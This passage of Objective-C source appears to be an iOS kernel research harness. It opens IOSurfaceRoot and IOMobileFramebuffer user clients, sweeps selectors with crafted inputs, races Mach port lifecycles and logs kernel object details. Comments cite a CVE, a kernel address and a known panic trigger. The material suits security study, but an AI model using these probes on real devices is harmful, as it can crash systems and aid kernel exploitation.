                                               evSlotOk[0], evSlotInv[0], evSlotOth[0], evSlotOk[1], evSlotInv[1], evSlotOth[1],
                                               evSlotOk[2], evSlotInv[2], evSlotOth[2], evSlotOk[3], evSlotInv[3], evSlotOth[3],
                                               evSlotOk[4], evSlotInv[4], evSlotOth[4], evSlotOk[5], evSlotInv[5], evSlotOth[5]];
                        // Also check sel[35] on a retained evConn with a fresh global surface, inspect es35Out kernel object & refs
                        kern_return_t evSyncLuKr = (kern_return_t)0xe00002bd, evSyncCallKr = (kern_return_t)0xe00002bd;
                        kern_return_t evSyncCall1Kr = (kern_return_t)0xe00002bd, evSyncKoKr = (kern_return_t)0xe00002bd;
                        unsigned int evSyncKoT = 0;
                        mach_port_urefs_t evSyncRefs = 0;
                        IOSurfaceRef evSyncSurf = IOSurfaceCreate((__bridge CFDictionaryRef)evRProps);
                        uint32_t evSyncSid = evSyncSurf ? IOSurfaceGetID(evSyncSurf) : realSid;
                        uint32_t evSyncPortSid = 0;
                        kp_io_connect_t evSyncConn = 0;
                        if (io->serviceOpen(srSvc, mach_task_self(), 0, &evSyncConn) == KERN_SUCCESS && evSyncConn) {
                            uint8_t *esBuf = (uint8_t *)calloc(1, 0xc68);
                            if (esBuf) {
                                uint64_t esIn = (uint64_t)evSyncSid;
                                size_t esSz = 0xc68;
                                evSyncLuKr = io->callMethod(evSyncConn, 4, &esIn, 1, NULL, 0, NULL, NULL, esBuf, &esSz);
                                for (int sry = 0; sry < 4 && evSyncLuKr != KERN_SUCCESS; sry++) {
                                    IOSurfaceRef esFb = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                                    if (!esFb) break;
                                    uint32_t esFbSid = IOSurfaceGetID(esFb);
                                    uint64_t esFbIn = (uint64_t)esFbSid;
                                    size_t esFbSz = 0xc68;
                                    kern_return_t esFbKr = io->callMethod(evSyncConn, 4, &esFbIn, 1, NULL, 0, NULL, NULL, esBuf, &esFbSz);
                                    if (esFbKr == KERN_SUCCESS) {
                                        if (evSyncSurf) CFRelease(evSyncSurf);
                                        evSyncSurf = esFb;
                                        evSyncSid = esFbSid;
                                        evSyncLuKr = esFbKr;
                                    } else {
                                        CFRelease(esFb);
                                    }
                                }
                                free(esBuf);
                            }
                            if (evSyncSurf) {
                                mach_port_t esMp = IOSurfaceCreateMachPort(evSyncSurf);
                                if (esMp != MACH_PORT_NULL) {
                                    IOSurfaceRef esLk = IOSurfaceLookupFromMachPort(esMp);
                                    if (esLk) {
                                        evSyncPortSid = IOSurfaceGetID(esLk);
                                        CFRelease(esLk);
                                    }
                                    mach_port_deallocate(mach_task_self(), esMp);
                                }
                            }
                            uint64_t es35In0[2] = { (uint64_t)evSyncSid, 0ULL };
                            uint64_t es35Out0 = 0; uint32_t es35Oc0 = 1;
                            mach_port_type_t esPt0 = 0;
                            mach_port_msgcount_t esQLim = 0;
                            kern_return_t esAttrKr = KERN_FAILURE;
                            evSyncCallKr = io->callMethod(evSyncConn, 35, es35In0, 2, NULL, 0, &es35Out0, &es35Oc0, NULL, NULL);
                            if (evSyncCallKr == KERN_SUCCESS && es35Out0) {
                                mach_port_type(mach_task_self(), (mach_port_name_t)es35Out0, &esPt0);
                                mach_port_limits_t eLim = {0}; mach_msg_type_number_t eLimC = MACH_PORT_LIMITS_INFO_COUNT;
                                esAttrKr = mach_port_get_attributes(mach_task_self(), (mach_port_name_t)es35Out0, MACH_PORT_LIMITS_INFO, (mach_port_info_t)&eLim, &eLimC);
                                if (esAttrKr == KERN_SUCCESS) esQLim = eLim.mpl_qlimit;
                                if (mpkoR35) {
                                    unsigned int koA = 0;
                                    evSyncKoKr = mpkoR35(mach_task_self(), (mach_port_name_t)es35Out0, &evSyncKoT, &koA);
                                }
                                mach_port_get_refs(mach_task_self(), (mach_port_name_t)es35Out0, MACH_PORT_RIGHT_SEND, &evSyncRefs);
                            }
                            uint64_t es35In1[2] = { (uint64_t)evSyncSid, 1ULL };
                            uint64_t es35Out1 = 0; uint32_t es35Oc1 = 1;
                            evSyncCall1Kr = io->callMethod(evSyncConn, 35, es35In1, 2, NULL, 0, &es35Out1, &es35Oc1, NULL, NULL);
                            int esEq = (evSyncCallKr == KERN_SUCCESS && evSyncCall1Kr == KERN_SUCCESS && es35Out0 && es35Out0 == es35Out1) ? 1 : 0;
                            if (evSyncCallKr == KERN_SUCCESS && evSyncCall1Kr == KERN_SUCCESS && es35Out0 && es35Out1 && es35Out0 != es35Out1) {
                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)es35Out1);
                            } else if (evSyncCall1Kr == KERN_SUCCESS && es35Out1 && es35Out0 == 0) {
                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)es35Out1);
                            }
                            if (evSyncCallKr == KERN_SUCCESS && es35Out0) {
                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)es35Out0);
                            }
                            evFailDiag = [evFailDiag stringByAppendingFormat:@"|fb=%u|sp=(pt=0x%x,at=0x%x:q=%u,eq=%d)", evFbSidFirst, (unsigned)esPt0, (unsigned)esAttrKr, (unsigned)esQLim, esEq];
                            io->serviceClose(evSyncConn);
                        }
                        if (evSyncSurf) CFRelease(evSyncSurf);
                        NSString *slotStr = [NSString stringWithFormat:@"%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d",
                                             slotOk[0], slotInv[0], slotOth[0], slotOk[1], slotInv[1], slotOth[1],
                                             slotOk[2], slotInv[2], slotOth[2], slotOk[3], slotInv[3], slotOth[3],
                                             slotOk[4], slotInv[4], slotOth[4], slotOk[5], slotInv[5], slotOth[5]];
                        [report appendFormat:@"  IOSurfaceRoot notify(sel17/18): lu4=0x%x(w=[0x%x,0x%x,0x%x]) nullWake=0x%x add=0x%x dup=0x%x rx=(cnt=%d,first=0x%x,id=0x%x,sz=%u,q=[0x%llx,0x%llx,0x%llx,0x%llx]) rem=0x%x rem2=0x%x sel32_c1=(kr=0x%x,nz=%lu,slot=0x%llx) postBind=(s38=0x%x[0x%llx,0x%llx],s41=0x%x,s30=0x%x(sz=%zu,w0=0x%llx),s36=0x%x[0x%llx,0x%llx]) closeB=(lu=0x%x,add=0x%x,xRem=0x%x,sRem=0x%x,cls=0x%x,post=0x%x) race24=(ok=%d,nr=%d,inv=%d,oth=%d:0x%x@%d,slots=[%@],last=0x%x,rx=%d,postRx=%d) postClose=(cls=0x%x,pt=0x%x,lu=0x%x,add=0x%x,s14=0x%x,s15=0x%x,inUse=%d->%d,rx=%d,rem=0x%x) sel35=(k0=0x%x:0x%llx/t=0x%x/r=%u->%u/eq=%d,k1=0x%x:0x%llx/t=0x%x/r=%u,k2=0x%x,km=0x%x,attr=0x%x:q=%u,ko=0x%x:t=%u/a=0x%x,c35=(lu=0x%x,call=0x%x,p=0x%llx,life=0x%x->0x%x->0x%x,rc=%u),s36=(kr=0x%x,p=0x%llx,id=0x%llx,life=0x%x->0x%x,rc=%u,ko=0x%x:t=%u),kz=0x%x,race=%d/%d/%d:0x%x(lu=%d(p=%d,g=%d,rt=%d):0x%x,sids=%u/%u,cn=%d,ko=%d,slots=[%@],sync=%x/%x/%x:sid=%u/%u:ko=%x:t=%u:r=%u,fdiag=[%@]))\n",
                         luKr, luW[0], luW[1], luW[2], nullWakeKr, addKr, dupKr, rxCount, firstRxKr, (unsigned)firstMsgId, (unsigned)firstMsgSz,
                         rxQ[0], rxQ[1], rxQ[2], rxQ[3], remKr, rem2Kr, kShAfterLu, (unsigned long)nzConn1, slotConn1,
                         pb38Kr, pb38Out[0], pb38Out[1], pb41Kr, pb30Kr, pb30StSz, pb30W0, pb36Kr, pb36Out[0], pb36Out[1],
                         bLuKr, bAddKr, bCrossRemKr, bSelfRemKr, bCloseKr, cAddKr,
                         raceOk, raceNotReady, raceInvDest, raceOther, raceOthCode, raceOthIdx, slotStr, raceLastAdd, raceRx, racePostRx,
                         pcClsKr, (unsigned)pcPt, pcLuKr, pcAddKr, pc14Kr, pc15Kr, pcInUsePre, pcInUsePost, pcRx, pcRemKr,
                         evKr0, evOut0, (unsigned)evPt0, (unsigned)evRefs0, (unsigned)evRefs0b, evSame0, evKr1, evOut1, (unsigned)evPt1, (unsigned)evRefs1, evKr2, (unsigned)evKindMask, evAttrKr, (unsigned)evQLim, evKoKr, evKoType, evKoAddr, evLu35Kr, evCall35Kr, evOut35, (unsigned)evPtPre, (unsigned)evPtSurfRel, (unsigned)evPtConnCls, (unsigned)evRefsCls, s36Kr, s36Out[0], s36Out[1], (unsigned)s36PtPre, (unsigned)s36PtCls, (unsigned)s36Refs, s36KoKr, s36KoType, evKrZ, evRaceOk, evRaceInv, evRaceOth, evRaceOthKr, evLuOk, evLuPropOk, evLuGlobOk, evLuRetryOk, evLuFirstErr, evOkSidFirst, evFailSidFirst, evCreateNull, evRaceKo, evSlotStr, evSyncLuKr, evSyncCallKr, evSyncCall1Kr, evSyncSid, evSyncPortSid, evSyncKoKr, evSyncKoT, (unsigned)evSyncRefs, evFailDiag];
                        mach_port_mod_refs(mach_task_self(), wakePort, MACH_PORT_RIGHT_SEND, -1);
                        mach_port_mod_refs(mach_task_self(), wakePort, MACH_PORT_RIGHT_RECEIVE, -1);
                    } else if (wakePort != MACH_PORT_NULL) {
                        mach_port_mod_refs(mach_task_self(), wakePort, MACH_PORT_RIGHT_RECEIVE, -1);
                    }
                    if (luOut) free(luOut);
                }
                // Check sel[32] shared page after sel=4 lookup_surface + useCount on a dedicated connection and global fresh surface
                kp_io_connect_t srConn32 = 0;
                NSMutableDictionary *gProps = [props mutableCopy];
                gProps[@"IOSurfaceIsGlobal"] = @YES;
                IOSurfaceRef surf32 = IOSurfaceCreate((__bridge CFDictionaryRef)gProps);
                uint32_t sid32 = surf32 ? IOSurfaceGetID(surf32) : realSid;
                if (io->serviceOpen(srSvc, mach_task_self(), 0, &srConn32) == KERN_SUCCESS && srConn32) {
                    uint64_t luIn32 = (uint64_t)sid32;
                    uint8_t *luOut32 = (uint8_t *)calloc(1, 0xc68);
                    size_t luSz32 = 0xc68;
                    kern_return_t kLu32 = luOut32 ? io->callMethod(srConn32, 4, &luIn32, 1, NULL, 0, NULL, NULL, luOut32, &luSz32) : (kern_return_t)0xe00002bd;
                    size_t s6Sz32 = 0xc68;
                    kern_return_t kS6_32 = (kLu32 != KERN_SUCCESS && luOut32) ? io->callMethod(srConn32, 6, &luIn32, 1, NULL, 0, NULL, NULL, luOut32, &s6Sz32) : kLu32;
                    uint64_t shVa32 = 0;
                    uint32_t shCnt32 = 1;
                    kern_return_t kSh32 = io->callMethod(srConn32, 32, NULL, 0, NULL, 0, &shVa32, &shCnt32, NULL, NULL);
                    uint64_t ucSc32[2] = { (uint64_t)sid32, 0 };
                    uint32_t lk32Seed = 0;
                    if (surf32) IOSurfaceLock(surf32, 0, &lk32Seed);
                    io->callMethod(srConn32, 14, ucSc32, 2, NULL, 0, NULL, NULL, NULL, NULL);
                    NSUInteger nzAfter = 0;
                    uint64_t slotAfter = 0;
                    if (kSh32 == KERN_SUCCESS && shVa32) {
                        const uint64_t *p32 = (const uint64_t *)(uintptr_t)shVa32;
                        for (NSUInteger si = 0; si < 2048; si++) {
                            if (p32[si] != 0) nzAfter++;
                        }
                        if (sid32 < 2048) slotAfter = p32[sid32];
                    }
                    io->callMethod(srConn32, 15, ucSc32, 2, NULL, 0, NULL, NULL, NULL, NULL);
                    if (surf32) IOSurfaceUnlock(surf32, 0, &lk32Seed);
                    [report appendFormat:@"  IOSurfaceRoot sel[32] post-lu4(sid=%u): sh=0x%llx(0x%x) lu4=0x%x s6=0x%x nz=%lu sidSlot=0x%llx\n",
                     sid32, shVa32, kSh32, kLu32, kS6_32, (unsigned long)nzAfter, slotAfter];
                    if (luOut32) free(luOut32);
                    io->serviceClose(srConn32);
                }
                if (surf32) CFRelease(surf32);
                io->serviceClose(srConn);
            }
            if (probeSurf) CFRelease(probeSurf);
        }
        if (srSvc) io->objectRelease(srSvc);

        CFMutableDictionaryRef fbMatch = io->matching("IOMobileFramebuffer");
        kp_io_service_t fbSvc = fbMatch ? io->getMatchingService(0, fbMatch) : 0;
        kp_io_connect_t fbConn = 0;
        if (fbSvc && io->serviceOpen(fbSvc, mach_task_self(), 0, &fbConn) == KERN_SUCCESS && fbConn) {
            uint64_t fb77a = 0, fb77b = 0;
            uint32_t fCnt = 1;
            kern_return_t fk1 = io->callMethod(fbConn, 77, NULL, 0, NULL, 0, &fb77a, &fCnt, NULL, NULL);
            usleep(10000);
            fCnt = 1;
            kern_return_t fk2 = io->callMethod(fbConn, 77, NULL, 0, NULL, 0, &fb77b, &fCnt, NULL, NULL);
            [report appendFormat:@"  IOFB t=0 sel[77] delta10ms: a=0x%llx(0x%x) b=0x%llx(0x%x) diff=%lld\n",
             fb77a, fk1, fb77b, fk2, (long long)(fb77b - fb77a)];
            io->serviceClose(fbConn);
        }
        if (fbSvc) io->objectRelease(fbSvc);
    }

    [report appendString:@"\n--- Phase 2: Open IOKit Drivers ucType Sweep (0..8) & Classes ---\n"];
    if (!io->ready) {
        [report appendString:@"  IOKit unavailable\nVERDICT: IOKIT_UNAVAILABLE\n"];
        return report;
    }

    struct { const char *svc; uint32_t maxType; } targets[] = {
        { "IOSurfaceRoot", 8 },
        { "IOMobileFramebuffer", 8 },
        { "IOGPU", 4 },
        { "AGXAccelerator", 4 },
        { "IOHIDEventService", 4 },
        { "AppleM2ScalerCSCDriver", 8 },
        { "AppleJPEGDriver", 8 }
    };
    for (size_t i = 0; i < sizeof(targets) / sizeof(targets[0]); i++) {
        CFMutableDictionaryRef match = io->matching(targets[i].svc);
        kp_io_service_t svc = match ? io->getMatchingService(0, match) : 0;
        if (!svc) {
            [report appendFormat:@"  %-24s service=NOT_FOUND\n", targets[i].svc];
            continue;
        }
        NSString *svcClass = KPCopyIOObjectClassName(io, svc);
        NSString *bundleId = nil;
        if (io->createCFProperty) {
            CFTypeRef p2 = io->createCFProperty(svc, CFSTR("CFBundleIdentifier"), kCFAllocatorDefault, 0);
            if (p2 && CFGetTypeID(p2) == CFStringGetTypeID()) bundleId = [(__bridge NSString *)p2 copy];
            if (p2) CFRelease(p2);
        }
        NSMutableArray<NSString *> *openTypes = [NSMutableArray array];
        kern_return_t firstDeny = KERN_SUCCESS;
        for (uint32_t t = 0; t <= targets[i].maxType; t++) {
            kp_io_connect_t conn = 0;
            kern_return_t kr = io->serviceOpen(svc, mach_task_self(), t, &conn);
            if (kr == KERN_SUCCESS && conn != 0) {
                [openTypes addObject:[NSString stringWithFormat:@"%u", t]];
                io->serviceClose(conn);
            } else if (t == 0) {
                firstDeny = kr;
            }
        }
        [report appendFormat:@"  %-24s svcClass=%@ open=[%@] deny0=0x%x\n",
         targets[i].svc, svcClass ?: @"<none>",
         openTypes.count ? [openTypes componentsJoinedByString:@","] : @"none",
         (unsigned)firstDeny];
        io->objectRelease(svc);
    }

    [report appendString:@"\n--- Phase 2B: IOMobileFramebuffer Open/Close Lifecycle (CVE-2026-112459) ---\n"];
    CFMutableDictionaryRef iofbMatch = io->matching("IOMobileFramebuffer");
    kp_io_service_t iofbSvc = iofbMatch ? io->getMatchingService(0, iofbMatch) : 0;
    if (iofbSvc) {
        for (uint32_t t = 0; t <= 2; t++) {
            int okCnt = 0;
            kern_return_t lastErr = KERN_SUCCESS;
            for (int i = 0; i < 50; i++) {
                kp_io_connect_t c = 0;
                kern_return_t okr = io->serviceOpen(iofbSvc, mach_task_self(), t, &c);
                if (okr == KERN_SUCCESS && c != 0) {
                    okCnt++;
                    io->serviceClose(c);
                } else {
                    lastErr = okr;
                }
            }
            [report appendFormat:@"  IOMobileFramebuffer type=%u cycle50: ok=%d/50 lastErr=0x%x\n", t, okCnt, lastErr];
        }

        // Phase 2C: IOMobileFramebufferUserClient sMethods (sel=68, 79, 85, 99, 27, 54, 75)
        if (io->callMethod) {
            kp_io_connect_t fbC = 0;
            if (io->serviceOpen(iofbSvc, mach_task_self(), 0, &fbC) == KERN_SUCCESS && fbC) {
                uint64_t pbtInc = 1;
                uint64_t sc68 = 0xb;
                kern_return_t s68bInc = io->callMethod(fbC, 68, &sc68, 1, &pbtInc, sizeof(pbtInc), NULL, NULL, NULL, NULL);
                uint64_t pbtDec = 0;
                kern_return_t s68bDec = io->callMethod(fbC, 68, &sc68, 1, &pbtDec, sizeof(pbtDec), NULL, NULL, NULL, NULL);
                NSMutableArray<NSString *> *s68Hits = [NSMutableArray array];
                for (uint64_t pbt = 0; pbt <= 20; pbt++) {
                    if (pbt == 0xb || pbt == 0x11) continue;
                    uint64_t v68[2] = { 0, 0 };
                    kern_return_t r68 = io->callMethod(fbC, 68, &pbt, 1, v68, sizeof(v68), NULL, NULL, NULL, NULL);
                    if (r68 != (kern_return_t)0xe00002c2 && r68 != (kern_return_t)0xe00002c7) {
                        [s68Hits addObject:[NSString stringWithFormat:@"%llu=0x%x", pbt, r68]];
                    }
                }
                NSMutableArray<NSString *> *s79Hits = [NSMutableArray array];
                for (uint64_t pbt = 0; pbt <= 15; pbt++) {
                    uint64_t sc79[2] = { pbt, 0 };
                    uint8_t out79[64] = {0};
                    size_t out79Sz = sizeof(out79);
                    kern_return_t r79 = io->callMethod(fbC, 79, sc79, 2, NULL, 0, NULL, NULL, out79, &out79Sz);
                    if (r79 != (kern_return_t)0xe00002c2 && r79 != (kern_return_t)0xe00002c7) {
                        [s79Hits addObject:[NSString stringWithFormat:@"%llu=0x%x(sz=%zu)", pbt, r79, out79Sz]];
                    }
                }
                NSMutableArray<NSString *> *s85Hits = [NSMutableArray array];
                for (uint64_t pbt = 0; pbt <= 8; pbt++) {
                    uint64_t sc85[2] = { pbt, 0 };
                    uint64_t in85 = 0;
                    kern_return_t r85 = io->callMethod(fbC, 85, sc85, 2, &in85, sizeof(in85), NULL, NULL, NULL, NULL);
                    if (r85 != (kern_return_t)0xe00002c2 && r85 != (kern_return_t)0xe00002c7) {
                        [s85Hits addObject:[NSString stringWithFormat:@"%llu=0x%x", pbt, r85]];
                    }
                }
                // sel=99 (stIn=16B: {userAddr, size}): MemDescRelay::withAddressRange -> map_memory_dart (DCPUtils.cpp:57 panics if len==0)
                typedef struct { uint64_t addr; uint32_t size; uint32_t pad; } KPIOFBSel99In;
                vm_address_t buf99 = 0;
                kern_return_t s99Kr = (kern_return_t)0xe00002bd;
                uint64_t out99 = 0;
                uint32_t out99c = 1;
                NSUInteger s99Diff = 0;
                uint32_t s99W0 = 0;
                if (vm_allocate(mach_task_self(), &buf99, 16384, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && buf99) {
                    memset((void *)buf99, 0x41, 16384);
                    KPIOFBSel99In in99 = { (uint64_t)buf99, 16384U, 0U };
                    s99Kr = io->callMethod(fbC, 99, NULL, 0, &in99, sizeof(in99), &out99, &out99c, NULL, NULL);
                    const uint8_t *p99 = (const uint8_t *)buf99;
                    for (size_t i99 = 0; i99 < 16384; i99++) {
                        if (p99[i99] != 0x41) s99Diff++;
                    }
                    memcpy(&s99W0, p99, sizeof(s99W0));
                    vm_deallocate(mach_task_self(), buf99, 16384);
                }
                uint8_t *out27 = (uint8_t *)calloc(1, 0xc0c);
                size_t out27Sz = 0xc0c;
                kern_return_t s27Kr = out27 ? io->callMethod(fbC, 27, NULL, 0, NULL, 0, NULL, NULL, out27, &out27Sz) : (kern_return_t)0xe00002bd;
                if (out27) free(out27);
                uint64_t sc54 = 0; uint8_t out54[0x48] = {0}; size_t out54Sz = sizeof(out54);
                kern_return_t s54Kr = io->callMethod(fbC, 54, &sc54, 1, NULL, 0, NULL, NULL, out54, &out54Sz);
                [report appendFormat:@"  IOFB t=0 sMethods: s68(0xb)=(0x%x,0x%x) s68=[%@] s79=[%@] s85=[%@] s99=0x%x(out=0x%llx,diff=%lu,w0=0x%x) s27=0x%x(sz=%zu) s54=0x%x\n",
                 s68bInc, s68bDec,
                 s68Hits.count ? [s68Hits componentsJoinedByString:@","] : @"none",
                 s79Hits.count ? [s79Hits componentsJoinedByString:@","] : @"none",
                 s85Hits.count ? [s85Hits componentsJoinedByString:@","] : @"none",
                 s99Kr, out99, (unsigned long)s99Diff, s99W0, s27Kr, out27Sz, s54Kr];

                // Probe sel=72 (register/unregister slot 0..11 in [uc+0x110], CVE-2026-112459 stop() loop) & sel=73
                NSMutableArray<NSString *> *s72Res = [NSMutableArray array];
                for (uint64_t slot = 0; slot <= 11; slot++) {
                    uint64_t reg[4] = { 0x4b50353433000001ULL, 0x11223344ULL, slot, 0 };
                    uint64_t unreg[4] = { 0, 0, slot, 0 };
                    kern_return_t rReg = io->callMethod(fbC, 72, reg, 4, NULL, 0, NULL, NULL, NULL, NULL);
                    uint64_t sc73[2] = { slot, 0 };
                    kern_return_t r73 = io->callMethod(fbC, 73, sc73, 2, NULL, 0, NULL, NULL, NULL, NULL);
                    kern_return_t rUnreg = io->callMethod(fbC, 72, unreg, 4, NULL, 0, NULL, NULL, NULL, NULL);
                    [s72Res addObject:[NSString stringWithFormat:@"%llu=(0x%x,73=0x%x,u=0x%x)", slot, rReg, r73, rUnreg]];
                }
                [report appendFormat:@"  IOFB t=0 sel72/73(slots 0..11): [%@]\n", [s72Res componentsJoinedByString:@", "]];

                // Probe sel=79 pbt=0xbc (supported block types list >= 0x104B) and supported pbt get_block_dcp
                uint32_t pbtList[65] = {0};
                uint64_t scBc[2] = { 0xbc, 0 };
                size_t pbtListSz = sizeof(pbtList);
                kern_return_t rBc = io->callMethod(fbC, 79, scBc, 2, NULL, 0, NULL, NULL, pbtList, &pbtListSz);
                uint32_t maxPbtSlots = (rBc == KERN_SUCCESS && pbtListSz >= 4) ? (uint32_t)((pbtListSz - 4) / 4) : 0;
                uint32_t pbtCnt = (rBc == KERN_SUCCESS && pbtListSz >= 4) ? pbtList[0] : 0;
                if (pbtCnt > maxPbtSlots) pbtCnt = maxPbtSlots;
                if (pbtCnt > 64) pbtCnt = 64;
                NSMutableArray<NSString *> *pbtArr = [NSMutableArray array];
                NSMutableArray<NSString *> *s79PbtHits = [NSMutableArray array];
                uint8_t *outBlk = (uint8_t *)calloc(1, 4096);
                for (uint32_t pi = 0; pi < pbtCnt; pi++) {
                    uint32_t pbtId = pbtList[1 + pi];
                    [pbtArr addObject:[NSString stringWithFormat:@"0x%x", pbtId]];
                    if (outBlk && pi < 32) {
                        uint64_t scP[2] = { (uint64_t)pbtId, 0 };
                        size_t outBlkSz = 4096;
                        kern_return_t rp = io->callMethod(fbC, 79, scP, 2, NULL, 0, NULL, NULL, outBlk, &outBlkSz);
                        if (rp != (kern_return_t)0xe00002c2 && rp != (kern_return_t)0xe00002c7) {
                            uint32_t w0 = 0, w1 = 0;
                            memcpy(&w0, outBlk, 4);
                            memcpy(&w1, outBlk + 4, 4);
                            [s79PbtHits addObject:[NSString stringWithFormat:@"0x%x=0x%x(sz=%zu,w=[0x%x,0x%x])", pbtId, rp, outBlkSz, w0, w1]];
                        }
                    }
                }
                if (outBlk) free(outBlk);
                [report appendFormat:@"  IOFB t=0 sel79(0xbc): kr=0x%x sz=%zu cnt=%u pbts=[%@] hits=[%@]\n",
                 rBc, pbtListSz, pbtCnt,
                 pbtArr.count ? [pbtArr componentsJoinedByString:@","] : @"none",
                 s79PbtHits.count ? [s79PbtHits componentsJoinedByString:@","] : @"none"];

                // Probe sel=85 (get_buf_block_dcp -> map_block_buf) with valid tag/addr_offs/size_offs from 0xfffffff0081acd50
                vm_address_t buf85 = 0;
                NSMutableArray<NSString *> *s85Blk = [NSMutableArray array];
                if (vm_allocate(mach_task_self(), &buf85, 16384, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && buf85) {
                    memset((void *)buf85, 0x42, 16384);
                    // pbt=0x16 (tag=1, a+16, s+24), pbt=0x1b (tag=5, a+24, s+16), pbt=0x31 (tag=1, a+16, s+12), pbt=0x3a (tag=1, a+12, s+8)
                    struct { uint64_t pbt; uint32_t tag; uint16_t aOff; uint16_t sOff; size_t sz; } s85Cases[] = {
                        { 0x16, 1, 16, 24, 32 },
                        { 0x1b, 5, 24, 16, 32 },
                        { 0x31, 1, 16, 12, 24 },
                        { 0x3a, 1, 12,  8, 20 }
                    };
                    for (size_t ci = 0; ci < sizeof(s85Cases) / sizeof(s85Cases[0]); ci++) {
                        uint8_t blkIn[64] = {0};
                        uint64_t sc85b[2] = { s85Cases[ci].pbt, 0 };
                        memcpy(blkIn, &s85Cases[ci].tag, 4);
                        uint64_t addrVal = (uint64_t)buf85;
                        uint32_t szVal = 4096U;
                        memcpy(blkIn + s85Cases[ci].aOff, &addrVal, 8);
                        memcpy(blkIn + s85Cases[ci].sOff, &szVal, 4);
                        kern_return_t kr85 = io->callMethod(fbC, 85, sc85b, 2, blkIn, s85Cases[ci].sz, NULL, NULL, NULL, NULL);
                        // Also test short struct (size=4 < addr_offs+8) boundary check added in 27.2
                        kern_return_t kr85Short = io->callMethod(fbC, 85, sc85b, 2, blkIn, 4, NULL, NULL, NULL, NULL);
                        [s85Blk addObject:[NSString stringWithFormat:@"0x%llx=(0x%x,sh=0x%x)", s85Cases[ci].pbt, kr85, kr85Short]];
                    }
                    vm_deallocate(mach_task_self(), buf85, 16384);
                }
                // Check sel=78 (set_block_dcp) and sel=79(0xbc) across ucType 0, 1, 2
                uint8_t in78[32] = {0};
                uint32_t tag1 = 1;
                memcpy(in78, &tag1, 4);
                uint64_t sc78[2] = { 0x16, 0 };
                kern_return_t r78t0 = io->callMethod(fbC, 78, sc78, 2, in78, sizeof(in78), NULL, NULL, NULL, NULL);
                kern_return_t r78t1 = (kern_return_t)0xe00002bd, r78t2 = (kern_return_t)0xe00002bd;
                kern_return_t r79t1 = (kern_return_t)0xe00002bd, r79t2 = (kern_return_t)0xe00002bd;
                uint32_t cnt79t1 = 0, cnt79t2 = 0;
                kp_io_connect_t fbC1 = 0, fbC2 = 0;
                if (io->serviceOpen(iofbSvc, mach_task_self(), 1, &fbC1) == KERN_SUCCESS && fbC1) {
                    r78t1 = io->callMethod(fbC1, 78, sc78, 2, in78, sizeof(in78), NULL, NULL, NULL, NULL);
                    uint32_t p1[65] = {0}; size_t p1Sz = sizeof(p1);
                    r79t1 = io->callMethod(fbC1, 79, scBc, 2, NULL, 0, NULL, NULL, p1, &p1Sz);
                    if (r79t1 == KERN_SUCCESS && p1Sz >= 4) cnt79t1 = p1[0];
                    io->serviceClose(fbC1);
                }
                if (io->serviceOpen(iofbSvc, mach_task_self(), 2, &fbC2) == KERN_SUCCESS && fbC2) {
                    r78t2 = io->callMethod(fbC2, 78, sc78, 2, in78, sizeof(in78), NULL, NULL, NULL, NULL);
                    uint32_t p2[65] = {0}; size_t p2Sz = sizeof(p2);
                    r79t2 = io->callMethod(fbC2, 79, scBc, 2, NULL, 0, NULL, NULL, p2, &p2Sz);
                    if (r79t2 == KERN_SUCCESS && p2Sz >= 4) cnt79t2 = p2[0];
                    io->serviceClose(fbC2);
                }
                [report appendFormat:@"  IOFB sel85=[%@] sel78(t0..2)=[0x%x,0x%x,0x%x] sel79bc(t1..2)=[0x%x:%u,0x%x:%u]\n",
                 [s85Blk componentsJoinedByString:@","], r78t0, r78t1, r78t2, r79t1, cnt79t1, r79t2, cnt79t2];

                // Probe IOMobileFramebuffer.framework swap symbols & main display handle (27.3b3/24C5058a swap_submit_with_tags diff)
                void *iomfbFw = dlopen("/System/Library/PrivateFrameworks/IOMobileFramebuffer.framework/IOMobileFramebuffer", RTLD_LAZY);
                if (iomfbFw) {
                    typedef kern_return_t (*kp_iomfb_main_fn)(void **);
                    typedef kern_return_t (*kp_iomfb_swap_create_fn)(void *, uint32_t *);
                    typedef kern_return_t (*kp_iomfb_swap_end_fn)(void *, uint32_t);
                    kp_iomfb_main_fn fMain = (kp_iomfb_main_fn)dlsym(iomfbFw, "IOMobileFramebufferGetMainDisplay");
                    kp_iomfb_swap_create_fn fSwapCreate = (kp_iomfb_swap_create_fn)dlsym(iomfbFw, "IOMobileFramebufferSwapCreate");
                    kp_iomfb_swap_end_fn fSwapEnd = (kp_iomfb_swap_end_fn)dlsym(iomfbFw, "IOMobileFramebufferSwapEnd");
                    void *fSwapSubmit = dlsym(iomfbFw, "IOMobileFramebufferSwapSubmit");
                    void *fSwapSetLayer = dlsym(iomfbFw, "IOMobileFramebufferSwapSetLayer");
                    void *mainDisp = NULL;
                    kern_return_t mainKr = fMain ? fMain(&mainDisp) : (kern_return_t)0xe00002bd;
                    uint32_t swapId = 0;
                    kern_return_t scKr = (mainKr == KERN_SUCCESS && mainDisp && fSwapCreate) ? fSwapCreate(mainDisp, &swapId) : (kern_return_t)0xe00002bd;
                    kern_return_t seKr = (scKr == KERN_SUCCESS && mainDisp && fSwapEnd) ? fSwapEnd(mainDisp, swapId) : (kern_return_t)0xe00002bd;
                    [report appendFormat:@"  IOMFB fw: syms=(main=%d,sc=%d,sl=%d,ss=%d,se=%d) main=0x%x(%p) swapCreate=0x%x(id=%u) swapEnd=0x%x\n",
                     fMain != NULL, fSwapCreate != NULL, fSwapSetLayer != NULL, fSwapSubmit != NULL, fSwapEnd != NULL,
                     (unsigned)mainKr, mainDisp, (unsigned)scKr, swapId, (unsigned)seKr];
                    typedef kern_return_t (*kp_iomfb_swap_begin_fn)(void *, uint32_t *);
                    typedef kern_return_t (*kp_iomfb_swap_cancel_fn)(void *, uint32_t);
                    typedef kern_return_t (*kp_iomfb_swap_end1_fn)(void *);
                    typedef kern_return_t (*kp_iomfb_get_size_fn)(void *, CGSize *);
                    typedef kern_return_t (*kp_iomfb_swap_set_layer_fn)(void *, int, IOSurfaceRef, CGRect, CGRect, int);
                    kp_iomfb_swap_begin_fn fSwapBegin = (kp_iomfb_swap_begin_fn)dlsym(iomfbFw, "IOMobileFramebufferSwapBegin");
